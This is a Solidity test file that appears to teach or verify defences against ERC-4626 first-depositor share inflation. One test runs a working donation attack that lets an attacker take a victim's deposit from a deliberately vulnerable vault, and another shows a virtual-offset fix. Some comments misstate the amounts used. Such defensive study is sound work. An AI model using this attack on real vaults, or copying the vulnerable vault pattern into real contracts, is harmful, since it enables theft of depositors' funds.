// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {MiniTest} from "./utils/MiniTest.sol";
import {MockToken} from "../src/MockToken.sol";
import {FixedVault4626, VulnerableVault4626} from "../src/Case04_VaultShareInflation.sol";

contract Case04_VaultShareInflationTest is MiniTest {
    MockToken usdc;
    VulnerableVault4626 vulnVault;
    FixedVault4626 fixedVault;

    address attacker = address(0xBAD);
    address victim = address(0xBEEF);

    function setUp() public {
        usdc = new MockToken("USD Coin", "USDC");
        vulnVault = new VulnerableVault4626(usdc);
        fixedVault = new FixedVault4626(usdc);

        usdc.mint(attacker, 200_000e6);
        usdc.mint(victim, 100_000e6);
    }

    function test_Exploit_FirstDepositorDonationStealsVictimDeposit() public {
        // 1. Attacker deposits 1 wei, then directly donates 100_000e6 + 1 wei so 1 share ~= 100k USDC
        vm.startPrank(attacker);
        usdc.approve(address(vulnVault), type(uint256).max);
        uint256 attackerShares = vulnVault.deposit(1, attacker);
        usdc.transfer(address(vulnVault), 100_000e6);
        vm.stopPrank();

        // 2. Victim deposits 199_999e6 (~$200k? using 100_000e6: victim gets 0 shares!)
        vm.startPrank(victim);
        usdc.approve(address(vulnVault), type(uint256).max);
        uint256 victimShares = vulnVault.deposit(99_999e6, victim);
        vm.stopPrank();

        assertEq(victimShares, 0, "victim minted 0 shares due to rounding");

        // 3. Attacker redeems their 1 share and steals victim's entire 99_999e6 deposit
        vm.prank(attacker);
        uint256 redeemed = vulnVault.redeem(attackerShares, attacker);

        assertGt(redeemed, 199_998e6, "attacker drained own donation plus victim deposit");
    }

    function test_Fix_VirtualOffsetNeutralizesDonationAttack() public {
        vm.startPrank(attacker);
        usdc.approve(address(fixedVault), type(uint256).max);
        uint256 attackerShares = fixedVault.deposit(1, attacker);
        usdc.transfer(address(fixedVault), 100_000e6);
        vm.stopPrank();

        vm.startPrank(victim);
        usdc.approve(address(fixedVault), type(uint256).max);
        uint256 victimShares = fixedVault.deposit(99_999e6, victim);
        uint256 victimRedeemed = fixedVault.redeem(victimShares, victim);
        vm.stopPrank();

        vm.prank(attacker);
        uint256 attackerRedeemed = fixedVault.redeem(attackerShares, attacker);

        // Victim retains >99.99% of principal while attacker forfeits ~50% of donation to virtual shares
        assertTrue(victimShares > 0, "victim minted non-zero shares");
        assertGt(victimRedeemed, 99_998e6, "victim lost principal");
        assertGt(60_000e6, attackerRedeemed, "attacker failed to profit from donation");
    }
}
